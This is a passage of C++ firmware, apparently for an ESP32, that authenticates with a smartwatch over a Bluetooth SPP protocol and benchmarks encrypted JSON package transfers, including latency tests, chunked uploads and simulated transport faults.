  const uint8_t* thirdparty = nullptr; size_t thirdpartyLength = 0, messageLength = 0;
  const uint8_t* message = nullptr;
  if (!protoVarintField(pb, pbLength, 1, type) || !protoVarintField(pb, pbLength, 2, id) || type != 20 || id != 9 ||
      !protoBytesField(pb, pbLength, 22, thirdparty, thirdpartyLength) || !protoBytesField(thirdparty, thirdpartyLength, 9, message, messageLength)) return false;
  return protoBytesField(message, messageLength, 2, content, contentLength);
}

bool containsAscii(const uint8_t* data, size_t length, const char* text) {
  const size_t textLength = strlen(text);
  if (!textLength || textLength > length) return false;
  for (size_t i = 0; i + textLength <= length; ++i) if (memcmp(data + i, text, textLength) == 0) return true;
  return false;
}

bool sendSppV2Protobuf(uint8_t sequence, const uint8_t* command, size_t commandLength) {
  if (commandLength + 2 > kSppV2PayloadMax) return false;
  if (!ensureScratchBuffers()) return false;
  uint8_t* payload = gRawCommandPayloadScratch;
  payload[0] = 1; payload[1] = 1;
  memcpy(payload + 2, command, commandLength);
  return writeSppV2Frame(3, sequence, payload, commandLength + 2);
}

bool extractWatchNonce(const SppV2Frame& frame, const uint8_t*& nonce, size_t& nonceLength, const uint8_t*& hmac, size_t& hmacLength) {
  if (frame.type != 3 || frame.payloadLength < 3 || (frame.payload[0] & 0x0f) != 1 || frame.payload[1] != 1) return false;
  const uint8_t* command = frame.payload + 2; const size_t commandLength = frame.payloadLength - 2;
  uint32_t subtype = 0;
  const uint8_t* auth = nullptr; size_t authLength = 0;
  if (!protoVarintField(command, commandLength, 2, subtype) || subtype != 26 || !protoBytesField(command, commandLength, 3, auth, authLength)) return false;
  const uint8_t* watchNonce = nullptr; size_t watchNonceLength = 0;
  if (!protoBytesField(auth, authLength, 31, watchNonce, watchNonceLength)) return false;
  return protoBytesField(watchNonce, watchNonceLength, 1, nonce, nonceLength) && protoBytesField(watchNonce, watchNonceLength, 2, hmac, hmacLength);
}

bool isAuthSuccess(const SppV2Frame& frame) {
  if (frame.type != 3 || frame.payloadLength < 3 || (frame.payload[0] & 0x0f) != 1 || frame.payload[1] != 1) return false;
  uint32_t subtype = 0;
  return protoVarintField(frame.payload + 2, frame.payloadLength - 2, 2, subtype) && subtype == 27;
}

uint8_t benchByte(uint32_t offset) {
  return static_cast<uint8_t>((offset * 29u + (offset >> 3) * 17u + 0x5du) & 0xffu);
}

void fillBenchBytes(uint32_t offset, uint8_t* output, size_t length) {
  for (size_t index = 0; index < length; ++index) output[index] = benchByte(offset + index);
}

bool sha256BenchData(uint32_t size, char output[65]) {
  const mbedtls_md_info_t* info = mbedtls_md_info_from_type(MBEDTLS_MD_SHA256);
  if (!info) return false;
  mbedtls_md_context_t context;
  mbedtls_md_init(&context);
  uint8_t chunk[kBenchChunkRawMax], digest[32];
  bool ok = mbedtls_md_setup(&context, info, 0) == 0 && mbedtls_md_starts(&context) == 0;
  for (uint32_t offset = 0; ok && offset < size; offset += sizeof(chunk)) {
    const size_t length = min(static_cast<uint32_t>(sizeof(chunk)), size - offset);
    fillBenchBytes(offset, chunk, length);
    ok = mbedtls_md_update(&context, chunk, length) == 0;
  }
  if (ok) ok = mbedtls_md_finish(&context, digest) == 0;
  mbedtls_md_free(&context);
  if (!ok) return false;
  static constexpr char hex[] = "0123456789abcdef";
  for (size_t index = 0; index < sizeof(digest); ++index) {
    output[index * 2] = hex[(digest[index] >> 4) & 15];
    output[index * 2 + 1] = hex[digest[index] & 15];
  }
  output[64] = '\0';
  mbedtls_platform_zeroize(digest, sizeof(digest));
  return true;
}

bool base64BenchEncode(const uint8_t* input, size_t length, char* output, size_t capacity) {
  static constexpr char table[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  const size_t required = ((length + 2) / 3) * 4 + 1;
  if (capacity < required) return false;
  size_t in = 0, out = 0;
  while (in < length) {
    const uint32_t a = input[in++];
    const bool hasB = in < length; const uint32_t b = hasB ? input[in++] : 0;
    const bool hasC = in < length; const uint32_t c = hasC ? input[in++] : 0;
    const uint32_t value = (a << 16) | (b << 8) | c;
    output[out++] = table[(value >> 18) & 63]; output[out++] = table[(value >> 12) & 63];
    output[out++] = hasB ? table[(value >> 6) & 63] : '='; output[out++] = hasC ? table[value & 63] : '=';
  }
  output[out] = '\0';
  return true;
}

bool jsonEscapeBenchString(const char* input, char* output, size_t capacity) {
  size_t out = 0;
  for (size_t in = 0; input[in] != '\0'; ++in) {
    const char value = input[in];
    const bool needsEscape = value == '"' || value == '\\';
    if (out + (needsEscape ? 2 : 1) >= capacity) return false;
    if (needsEscape) output[out++] = '\\';
    output[out++] = value;
  }
  output[out] = '\0';
  return true;
}

void configureBenchSessionRenewal(const uint8_t secret[16], const uint8_t encKey[16], const uint8_t decKey[16]) {
  memcpy(gBenchSessionSecret, secret, sizeof(gBenchSessionSecret));
  memcpy(gBenchSessionEncKey, encKey, sizeof(gBenchSessionEncKey));
  memcpy(gBenchSessionDecKey, decKey, sizeof(gBenchSessionDecKey));
  gBenchSessionRenewals = 0;
  gBenchSessionRenewalEnabled = true;
}

void clearBenchSessionRenewal() {
  gBenchSessionRenewalEnabled = false;
  gBenchSessionRenewals = 0;
  mbedtls_platform_zeroize(gBenchSessionSecret, sizeof(gBenchSessionSecret));
  mbedtls_platform_zeroize(gBenchSessionEncKey, sizeof(gBenchSessionEncKey));
  mbedtls_platform_zeroize(gBenchSessionDecKey, sizeof(gBenchSessionDecKey));
}

bool renewBenchSppSession(uint8_t& sequence) {
  if (!gBenchSessionRenewalEnabled) return false;

  Serial.printf("SPP_SESSION_RENEW start old_sequence=%u renewals=%lu\n",
                static_cast<unsigned>(sequence),
                static_cast<unsigned long>(gBenchSessionRenewals));

  // A benchmark send only renews after the previous application ACK completed,
  // so no application response should still be pending here.
  if (watchBt.write(kSppV2SessionStartRequest, sizeof(kSppV2SessionStartRequest)) != sizeof(kSppV2SessionStartRequest)) {
    Serial.println("SPP_SESSION_RENEW_FAIL stage=session_write");
    return false;
  }

  SppV2Frame& frame = gSharedSppFrame;
  bool sessionReady = false;
  uint32_t deadline = millis() + kWatchVersionResponseTimeoutMs;
  while (millis() < deadline) {
    if (!readSppV2Frame(frame, deadline - millis())) break;
    if (frame.type == 3) writeSppV2Frame(1, frame.sequence, nullptr, 0);
    if (frame.type == 2 && frame.payloadLength >= 1 && frame.payload[0] == 2) {
      sessionReady = true;
      break;
    }
  }
  if (!sessionReady) {
    Serial.println("SPP_SESSION_RENEW_FAIL stage=session_response");
    return false;
  }

  uint8_t phoneNonce[16]{};
  uint8_t step3[160]{};
  size_t step3Length = 0;
  esp_fill_random(phoneNonce, sizeof(phoneNonce));
  uint8_t nonceCommand[27] = {0x08, 1, 0x10, 26, 0x1a, 21, 0xf2, 0x01, 18, 0x0a, 16};
  memcpy(nonceCommand + 11, phoneNonce, sizeof(phoneNonce));
  if (!sendSppV2Protobuf(0, nonceCommand, sizeof(nonceCommand))) {
    Serial.println("SPP_SESSION_RENEW_FAIL stage=nonce_write");
    mbedtls_platform_zeroize(phoneNonce, sizeof(phoneNonce));
    return false;
  }

  const uint8_t* watchNonce = nullptr;
  const uint8_t* watchHmac = nullptr;
  size_t watchNonceLength = 0, watchHmacLength = 0;
  deadline = millis() + kWatchVersionResponseTimeoutMs;
  while (millis() < deadline) {
    if (!readSppV2Frame(frame, deadline - millis())) break;
    if (frame.type == 3) writeSppV2Frame(1, frame.sequence, nullptr, 0);
    if (extractWatchNonce(frame, watchNonce, watchNonceLength, watchHmac, watchHmacLength)) break;
  }
  if (!watchNonce || watchNonceLength != 16 || watchHmacLength != 32 ||
      !buildStep3(gBenchSessionSecret, phoneNonce, watchNonce, watchHmac, step3, step3Length,
                  gBenchSessionDecKey, gBenchSessionEncKey)) {
    Serial.println("SPP_SESSION_RENEW_FAIL stage=nonce_or_key");
    mbedtls_platform_zeroize(phoneNonce, sizeof(phoneNonce));
    mbedtls_platform_zeroize(step3, sizeof(step3));
    return false;
  }

  if (!sendSppV2Protobuf(1, step3, step3Length)) {
    Serial.println("SPP_SESSION_RENEW_FAIL stage=auth_write");
    mbedtls_platform_zeroize(phoneNonce, sizeof(phoneNonce));
    mbedtls_platform_zeroize(step3, sizeof(step3));
    return false;
  }

  bool authenticated = false;
  deadline = millis() + kWatchVersionResponseTimeoutMs;
  while (millis() < deadline) {
    if (!readSppV2Frame(frame, deadline - millis())) break;
    if (frame.type == 3) writeSppV2Frame(1, frame.sequence, nullptr, 0);
    if (isAuthSuccess(frame)) {
      authenticated = true;
      break;
    }
  }

  mbedtls_platform_zeroize(phoneNonce, sizeof(phoneNonce));
  mbedtls_platform_zeroize(step3, sizeof(step3));
  if (!authenticated) {
    Serial.println("SPP_SESSION_RENEW_FAIL stage=auth_response");
    return false;
  }

  sequence = 2;
  ++gBenchSessionRenewals;
  Serial.printf("SPP_SESSION_RENEW_OK new_sequence=%u renewals=%lu\n",
                static_cast<unsigned>(sequence),
                static_cast<unsigned long>(gBenchSessionRenewals));
  return true;
}

bool ensureBenchSppSequenceBudget(uint8_t& sequence) {
  if (!gBenchSessionRenewalEnabled || sequence < kBenchSppRenewAtSequence) return true;
  Serial.printf("SPP_SEQUENCE_GUARD sequence=%u threshold=%u\n",
                static_cast<unsigned>(sequence),
                static_cast<unsigned>(kBenchSppRenewAtSequence));
  return renewBenchSppSession(sequence);
}

bool sendBenchJson(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const char* text) {
  if (!ensureBenchSppSequenceBudget(sequence)) {
    Serial.println("BENCH_SEND_FAIL reason=spp_session_renewal");
    return false;
  }
  const size_t length = strlen(text);
  if (!ensureScratchBuffers()) return false;
  uint8_t* packet = gRawCommandPayloadScratch;
  size_t packetLength = 0;
  const uint8_t* activeKey = gBenchSessionRenewalEnabled ? gBenchSessionEncKey : encKey;
  return length < kSppV2PayloadMax &&
         buildQuickAppMessage(app, reinterpret_cast<const uint8_t*>(text), length,
                              packet, kSppV2PayloadMax, packetLength) &&
         sendEncryptedWatchPb(sequence, activeKey, packet, packetLength);
}

bool waitBenchReply(const uint8_t decKey[16], const char* type, const char* phase, int expectedSequence, uint32_t timeoutMs, bool* duplicate = nullptr, char* hash = nullptr) {
  const uint32_t startedAt = millis();
  if (duplicate) *duplicate = false;
  if (hash) hash[0] = '\0';
  uint32_t frames = 0, nonData = 0, decryptFail = 0, quickAppParseFail = 0, otherPb = 0, jsonFail = 0, wrongType = 0, wrongPhase = 0, wrongSequence = 0;
  while (millis() - startedAt < timeoutMs) {
    const uint32_t remaining = timeoutMs - (millis() - startedAt);
    SppV2Frame& frame = gSharedSppFrame;
    if (!readSppV2Frame(frame, remaining)) break;
    ++frames;
    if (frame.type != 3) { ++nonData; continue; }
    writeSppV2Frame(1, frame.sequence, nullptr, 0);
    const uint8_t* incoming = nullptr; size_t incomingLength = 0, contentLength = 0; const uint8_t* content = nullptr;
    const uint8_t* activeDecKey = gBenchSessionRenewalEnabled ? gBenchSessionDecKey : decKey;
    if (!decryptWatchPb(frame, activeDecKey, incoming, incomingLength)) { ++decryptFail; continue; }
    if (!parseQuickAppMessage(incoming, incomingLength, content, contentLength)) {
      // Not every encrypted protobuf delivered by the watch is a QuickApp
      // message. Classify readable outer protobufs separately so unrelated
      // asynchronous traffic is not falsely reported as corruption.
      uint32_t outerType = 0, outerId = 0;
      const bool hasOuterType = protoVarintField(incoming, incomingLength, 1, outerType);
      const bool hasOuterId = protoVarintField(incoming, incomingLength, 2, outerId);
      if (hasOuterType && hasOuterId && (outerType != 20 || outerId != 9)) {
        ++otherPb;
        Serial.printf("BENCH_PB_OTHER frame_seq=%u pb_type=%lu pb_id=%lu pb_len=%u\n",
                      static_cast<unsigned>(frame.sequence),
                      static_cast<unsigned long>(outerType),
                      static_cast<unsigned long>(outerId),
                      static_cast<unsigned>(incomingLength));
      } else {
        ++quickAppParseFail;
        Serial.printf("BENCH_APP_PARSE_FAIL frame_seq=%u pb_type=%s pb_id=%s pb_len=%u head=",
                      static_cast<unsigned>(frame.sequence),
                      hasOuterType ? String(outerType).c_str() : "?",
                      hasOuterId ? String(outerId).c_str() : "?",
                      static_cast<unsigned>(incomingLength));
        const size_t headLength = min<size_t>(incomingLength, 16);
        for (size_t i = 0; i < headLength; ++i) Serial.printf("%02x", incoming[i]);
        Serial.println();
      }
      continue;
    }
    static JsonDocument document;
    document.clear();
    if (deserializeJson(document, content, contentLength)) { ++jsonFail; continue; }
    const char* gotType = document["type"] | "";
    JsonObject payload = document["payload"].as<JsonObject>();
    if (strcmp(gotType, "capabilities_response") == 0) {
      Serial.printf("BENCH_CAPS buildTag=%s\n", String(payload["buildTag"] | "missing").c_str());
    }
    if (strcmp(gotType, "pong") != 0) {
      Serial.printf("BENCH_RX type=%s phase=%s code=%s sequence=%d replyTo=%s\n",
                    gotType,
                    String(payload["phase"] | "").c_str(),
                    String(payload["code"] | "").c_str(),
                    payload["sequence"] | -1,
                    String(document["replyTo"] | "").c_str());
    }
    if (strcmp(gotType, "package_status") == 0 && payload["ok"].is<bool>() && !payload["ok"].as<bool>()) {
      Serial.printf("BENCH_REMOTE_ERROR code=%s message=%s\n", String(payload["code"] | "unknown").c_str(), String(payload["message"] | "").c_str());
      return false;
    }
    if (strcmp(gotType, type) == 0 && payload["ok"].is<bool>() && !payload["ok"].as<bool>()) {
      Serial.printf("BENCH_REMOTE_ERROR type=%s code=%s message=%s\n", gotType, String(payload["code"] | "unknown").c_str(), String(payload["message"] | "").c_str());
      return false;
    }
    if (strcmp(gotType, "package_status") == 0) {
      Serial.printf("PKG_STATUS_REPLY_RX type=%s replyTo=%s phase=%s ok=%s\n",
                    gotType,
                    String(document["replyTo"] | "").c_str(),
                    String(payload["phase"] | "").c_str(),
                    payload["ok"].is<bool>() && payload["ok"].as<bool>() ? "true" : "false");
      JsonObject diag = payload["transportDiag"].as<JsonObject>();
      if (!diag.isNull()) {
        Serial.printf("BENCH_CHUNK_PATH_DIAG expected_seq=%d expected_offset=%ld inflight=%s inflight_seq=%d inflight_offset=%ld rx_count=%ld last_rx_seq=%d last_rx_offset=%ld last_write_seq=%d last_write_offset=%ld last_ack_seq=%d last_ack_next=%ld ack_count=%ld ack_send_success_seq=%d ack_send_success_count=%ld ack_send_fail_seq=%d ack_send_fail_code=%s recovered_count=%ld\n",
                      diag["expectedSequence"] | -1,
                      static_cast<long>(diag["expectedOffset"] | -1),
                      (diag["inFlight"] | false) ? "true" : "false",
                      diag["inFlightSequence"] | -1,
                      static_cast<long>(diag["inFlightOffset"] | -1),
                      static_cast<long>(diag["rxCount"] | -1),
                      diag["lastRxSequence"] | -1,
                      static_cast<long>(diag["lastRxOffset"] | -1),
                      diag["lastWriteSequence"] | -1,
                      static_cast<long>(diag["lastWriteOffset"] | -1),
                      diag["lastAckSequence"] | -1,
                      static_cast<long>(diag["lastAckNextOffset"] | -1),
                      static_cast<long>(diag["ackCount"] | -1),
                      diag["lastAckSendSuccessSequence"] | -1,
                      static_cast<long>(diag["ackSendSuccessCount"] | -1),
                      diag["lastAckSendFailSequence"] | -1,
                      String(diag["lastAckSendFailCode"] | "").c_str(),
                      static_cast<long>(diag["recoveredCount"] | -1));
      }
    }
    if (strcmp(gotType, type) != 0) { ++wrongType; continue; }
    if (phase && strcmp(payload["phase"] | "", phase) != 0) { ++wrongPhase; continue; }
    const int receivedSequence = payload["sequence"] | -1;
    if (expectedSequence >= 0 && receivedSequence != expectedSequence) { ++wrongSequence; continue; }
    if (duplicate) *duplicate = payload["duplicate"] | false;
    if (hash) snprintf(hash, 65, "%s", String(payload["sha256"] | "").c_str());
    return true;
  }
  Serial.printf("BENCH_WAIT_TIMEOUT expected_type=%s expected_phase=%s expected_sequence=%d frames=%lu non_data=%lu decrypt_fail=%lu app_parse_fail=%lu other_pb=%lu json_fail=%lu wrong_type=%lu wrong_phase=%lu wrong_sequence=%lu rx_dropped=%lu\n",
                type ? type : "",
                phase ? phase : "",
                expectedSequence,
                static_cast<unsigned long>(frames),
                static_cast<unsigned long>(nonData),
                static_cast<unsigned long>(decryptFail),
                static_cast<unsigned long>(quickAppParseFail),
                static_cast<unsigned long>(otherPb),
                static_cast<unsigned long>(jsonFail),
                static_cast<unsigned long>(wrongType),
                static_cast<unsigned long>(wrongPhase),
                static_cast<unsigned long>(wrongSequence),
                static_cast<unsigned long>(watchRxDroppedBytes));
  logStackHighWater("bench_wait_timeout");
  logSppRxParserState("bench_wait_timeout");
  return false;
}

struct BenchCounters {
  uint32_t errors = 0;
  uint32_t retries = 0;
  uint32_t duplicates = 0;
  uint32_t ackTimeouts = 0;
};

enum BenchFault : uint8_t {
  kBenchFaultNone = 0,
  kBenchFaultPause = 1,
  kBenchFaultDropAck = 2,
  kBenchFaultDuplicate = 4,
  kBenchFaultAbort = 8,
  kBenchFaultDropDurableAck = 16,
};

bool runBenchControlProbe(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  static char text[256];
  int length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_caps\",\"timestamp\":%lu,\"type\":\"capabilities_request\",\"payload\":{}}", static_cast<unsigned long>(millis()));
  const bool caps = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "capabilities_response", nullptr, -1, kBenchControlTimeoutMs);
  Serial.printf("BENCH_CONTROL capabilities=%s\n", caps ? "PASS" : "FAIL");
  if (!caps) return false;

  delay(kBenchControlGapMs);
  length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_status\",\"timestamp\":%lu,\"type\":\"package_status\",\"payload\":{\"query\":true}}", static_cast<unsigned long>(millis()));
  Serial.println("PKG_STATUS_TX id=bench_status type=package_status");
  const bool status = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "package_status", nullptr, -1, kBenchControlTimeoutMs);
  Serial.printf("BENCH_CONTROL package_status=%s\n", status ? "PASS" : "FAIL");
  if (!status) return false;

  // Always clear stale benchmark state from a previously interrupted run.
  length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_cleanup\",\"timestamp\":%lu,\"type\":\"package_abort\",\"payload\":{}}", static_cast<unsigned long>(millis()));
  const bool cleanup = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "package_status", nullptr, -1, kBenchControlTimeoutMs);
  Serial.printf("BENCH_CONTROL cleanup=%s\n", cleanup ? "PASS" : "FAIL");
  return cleanup;
}

bool runBenchPingTest(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  static uint32_t samples[100]; memset(samples, 0, sizeof(samples));
  uint32_t total = 0, minimum = UINT32_MAX, maximum = 0; uint16_t success = 0;
  for (uint16_t index = 0; index < 100; ++index) {
    static char text[256];
    const int length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_ping_%u\",\"timestamp\":%lu,\"type\":\"ping\",\"payload\":{\"from\":\"esp32\"}}", static_cast<unsigned>(index), static_cast<unsigned long>(millis()));
    const uint32_t started = millis();
    if (length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "pong", nullptr, -1, kBenchAckTimeoutMs)) {
      const uint32_t elapsed = millis() - started; samples[success++] = elapsed; total += elapsed; minimum = min(minimum, elapsed); maximum = max(maximum, elapsed);
    }
  }
  for (uint16_t i = 1; i < success; ++i) for (uint16_t j = i; j > 0 && samples[j] < samples[j - 1]; --j) { const uint32_t swap = samples[j]; samples[j] = samples[j - 1]; samples[j - 1] = swap; }
  const uint32_t p95 = success ? samples[(success * 95 + 99) / 100 - 1] : 0;
  Serial.println("PING_TEST");
  Serial.printf("count=100\nsuccess=%u\nloss=%u\navg_ms=%lu\nmin_ms=%lu\nmax_ms=%lu\np95_ms=%lu\n", static_cast<unsigned>(success), static_cast<unsigned>(100 - success), static_cast<unsigned long>(success ? total / success : 0), static_cast<unsigned long>(success ? minimum : 0), static_cast<unsigned long>(maximum), static_cast<unsigned long>(p95));
  return success == 100;
}

bool runBenchFile(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16], uint32_t size, size_t chunkSize, BenchCounters& counters, uint8_t faults = kBenchFaultNone, const char* storageMode = nullptr) {
  if (chunkSize > kBenchChunkRawMax) { Serial.printf("BENCH_CHUNK_SKIPPED chunk_size=%u reason=spp_message_limit\n", static_cast<unsigned>(chunkSize)); return false; }
  static char hash[65], receivedHash[65], packageId[32], text[kSppV2PayloadMax];
  if (!sha256BenchData(size, hash)) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=sha256"); return false; }
  snprintf(packageId, sizeof(packageId), "bench_%08lx", static_cast<unsigned long>(esp_random()));
  logStackHighWater("bench_file_begin");

  int length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_begin\",\"timestamp\":%lu,\"type\":\"package_begin\",\"payload\":{\"packageId\":\"%s\",\"packageType\":\"comic\",\"fileCount\":1,\"totalSize\":%lu}}", static_cast<unsigned long>(millis()), packageId, static_cast<unsigned long>(size));
  if (length <= 0 || static_cast<size_t>(length) >= sizeof(text) || !sendBenchJson(app, sequence, encKey, text)) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=package_begin_send"); return false; }
  if (!waitBenchReply(decKey, "package_status", "begun", -1, kBenchControlTimeoutMs)) {
    ++counters.errors;
    Serial.println("BENCH_STAGE_FAIL stage=package_begin_reply");
    // Query state once more: if this returns, the router is alive and the log
    // reveals whether begin is stuck in filesystem setup or its reply was lost.
    length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_begin_diag\",\"timestamp\":%lu,\"type\":\"package_status\",\"payload\":{}}", static_cast<unsigned long>(millis()));
    if (length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text)) (void)waitBenchReply(decKey, "package_status", nullptr, -1, 2500);
    return false;
  }

  static char manifest[256], escapedManifest[512];
  snprintf(manifest, sizeof(manifest), "{\"format\":\"hoshino-package\",\"formatVersion\":1,\"type\":\"comic\",\"id\":\"%s\",\"files\":[{\"path\":\"bench.bin\",\"size\":%lu,\"sha256\":\"%s\"}]}", packageId, static_cast<unsigned long>(size), hash);
  if (!jsonEscapeBenchString(manifest, escapedManifest, sizeof(escapedManifest))) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=manifest_escape"); return false; }
  length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_manifest\",\"timestamp\":%lu,\"type\":\"package_manifest\",\"payload\":{\"text\":\"%s\"}}", static_cast<unsigned long>(millis()), escapedManifest);
  if (length <= 0 || static_cast<size_t>(length) >= sizeof(text) || !sendBenchJson(app, sequence, encKey, text) || !waitBenchReply(decKey, "package_status", "manifest_saved", -1, kBenchControlTimeoutMs)) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=manifest"); return false; }
  if (storageMode && storageMode[0]) {
    length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_file\",\"timestamp\":%lu,\"type\":\"package_file_begin\",\"payload\":{\"path\":\"bench.bin\",\"size\":%lu,\"sha256\":\"%s\",\"storageMode\":\"%s\"}}", static_cast<unsigned long>(millis()), static_cast<unsigned long>(size), hash, storageMode);
  } else {
    length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_file\",\"timestamp\":%lu,\"type\":\"package_file_begin\",\"payload\":{\"path\":\"bench.bin\",\"size\":%lu,\"sha256\":\"%s\"}}", static_cast<unsigned long>(millis()), static_cast<unsigned long>(size), hash);
  }
  if (length <= 0 || static_cast<size_t>(length) >= sizeof(text) || !sendBenchJson(app, sequence, encKey, text) || !waitBenchReply(decKey, "package_status", "file_begin", -1, kBenchControlTimeoutMs)) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=file_begin"); return false; }

  const uint32_t started = millis(); static uint8_t raw[kBenchChunkRawMax]; static char encoded[4 * ((kBenchChunkRawMax + 2) / 3) + 1];
  uint32_t offset = 0, sequenceNo = 0;
  while (offset < size) {
    if ((faults & kBenchFaultPause) && sequenceNo == 2) {
      Serial.println("BENCH_FAULT_A_PAUSE duration_ms=2000");
      delay(2000);
    }
    const size_t currentSize = min(static_cast<uint32_t>(chunkSize), size - offset);
    fillBenchBytes(offset, raw, currentSize);
    if (!base64BenchEncode(raw, currentSize, encoded, sizeof(encoded))) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=base64"); return false; }
    length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_chunk_%lu\",\"timestamp\":%lu,\"type\":\"package_file_chunk\",\"payload\":{\"offset\":%lu,\"sequence\":%lu,\"data\":\"%s\"}}", static_cast<unsigned long>(sequenceNo), static_cast<unsigned long>(millis()), static_cast<unsigned long>(offset), static_cast<unsigned long>(sequenceNo), encoded);
    if (length <= 0 || static_cast<size_t>(length) >= sizeof(text)) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=chunk_json_size"); return false; }
    if ((sequenceNo % 16u) == 0u) {
      Serial.printf("BENCH_CHUNK_PROGRESS app_sequence=%lu offset=%lu spp_next=%u renewals=%lu\n",
                    static_cast<unsigned long>(sequenceNo),
                    static_cast<unsigned long>(offset),
                    static_cast<unsigned>(sequence),
                    static_cast<unsigned long>(gBenchSessionRenewals));
    }
    bool acknowledged = false;
    for (uint8_t attempt = 0; attempt <= kBenchChunkRetries && !acknowledged; ++attempt) {
      bool duplicate = false;
      if (!sendBenchJson(app, sequence, encKey, text)) break;
      if ((faults & kBenchFaultDropAck) && sequenceNo == 3 && attempt == 0) {
        (void)waitBenchReply(decKey, "package_chunk_ack", nullptr, static_cast<int>(sequenceNo), kBenchAckTimeoutMs);
        ++counters.ackTimeouts; ++counters.retries;
        Serial.println("BENCH_FAULT_B_RETRY simulated_ack_drop=true");
        continue;
      }
      if ((faults & kBenchFaultDropDurableAck) && sequenceNo == 15 && attempt == 0) {
        (void)waitBenchReply(decKey, "package_chunk_ack", nullptr, static_cast<int>(sequenceNo), kBenchAckTimeoutMs);
        ++counters.ackTimeouts; ++counters.retries;
        Serial.println("BENCH_FAULT_D_DURABLE_ACK_RETRY simulated_ack_drop=true sequence=15");
        continue;
      }
      acknowledged = waitBenchReply(decKey, "package_chunk_ack", nullptr, static_cast<int>(sequenceNo), kBenchAckTimeoutMs, &duplicate);
      if (duplicate) ++counters.duplicates;
      if (!acknowledged) { ++counters.ackTimeouts; if (attempt < kBenchChunkRetries) ++counters.retries; }
    }
    if (!acknowledged) {
      ++counters.errors;
      Serial.printf("BENCH_STAGE_FAIL stage=chunk_ack sequence=%lu offset=%lu spp_next=%u renewals=%lu\n",
                    static_cast<unsigned long>(sequenceNo),
                    static_cast<unsigned long>(offset),
                    static_cast<unsigned>(sequence),
                    static_cast<unsigned long>(gBenchSessionRenewals));
      // One low-frequency control-plane query after the first real failure.
      // package_status now exposes a read-only in-memory snapshot showing
      // whether this exact chunk reached the QuickApp, committed to storage,
      // and reached the ACK send call. This avoids guessing between forward
      // SPP loss, system.file stall, and reverse-path loss.
      length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_chunk_diag\",\"timestamp\":%lu,\"type\":\"package_status\",\"payload\":{\"query\":true}}", static_cast<unsigned long>(millis()));
      bool diagOk = false;
      if (length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text)) {
        diagOk = waitBenchReply(decKey, "package_status", nullptr, -1, 3000);
        Serial.printf("BENCH_CHUNK_PATH_QUERY %s\n", diagOk ? "PASS" : "FAIL");
      } else {
        Serial.println("BENCH_CHUNK_PATH_QUERY SEND_FAIL");
      }
      if (!diagOk) {
        length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_postfail_ping\",\"timestamp\":%lu,\"type\":\"ping\",\"payload\":{\"from\":\"esp32_postfail\"}}", static_cast<unsigned long>(millis()));
        const bool pingOk = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "pong", nullptr, -1, 3000);
        Serial.printf("BENCH_POSTFAIL_PING %s\n", pingOk ? "PASS" : "FAIL");
      }
      logSppRxParserState("chunk_failure_exit");
      return false;
    }
    if (gBenchInterChunkGapMs > 0) delay(gBenchInterChunkGapMs);
    if ((faults & kBenchFaultDuplicate) && sequenceNo == 4) {
      bool duplicate = false;
      if (!sendBenchJson(app, sequence, encKey, text) || !waitBenchReply(decKey, "package_chunk_ack", nullptr, static_cast<int>(sequenceNo), kBenchAckTimeoutMs, &duplicate) || !duplicate) { ++counters.errors; Serial.println("BENCH_STAGE_FAIL stage=duplicate_idempotency"); return false; }
      ++counters.duplicates;
      Serial.println("BENCH_FAULT_C_DUPLICATE duplicate_ack=true");
    }
    offset += currentSize; ++sequenceNo;
    if ((faults & kBenchFaultAbort) && sequenceNo == 5) {
      length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_abort_midfile\",\"timestamp\":%lu,\"type\":\"package_abort\",\"payload\":{}}", static_cast<unsigned long>(millis()));
      const bool abortOk = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "package_status", nullptr, -1, kBenchControlTimeoutMs);
      Serial.println("BENCH_RECOVERY_NOT_FALSE_SUCCESS phase=package_abort_requested");
      Serial.printf("BENCH_RECOVERY midfile_abort=%s transferred_bytes=%lu\n", abortOk ? "PASS" : "FAIL", static_cast<unsigned long>(offset));
      if (!abortOk) ++counters.errors;
      return abortOk;
    }
  }

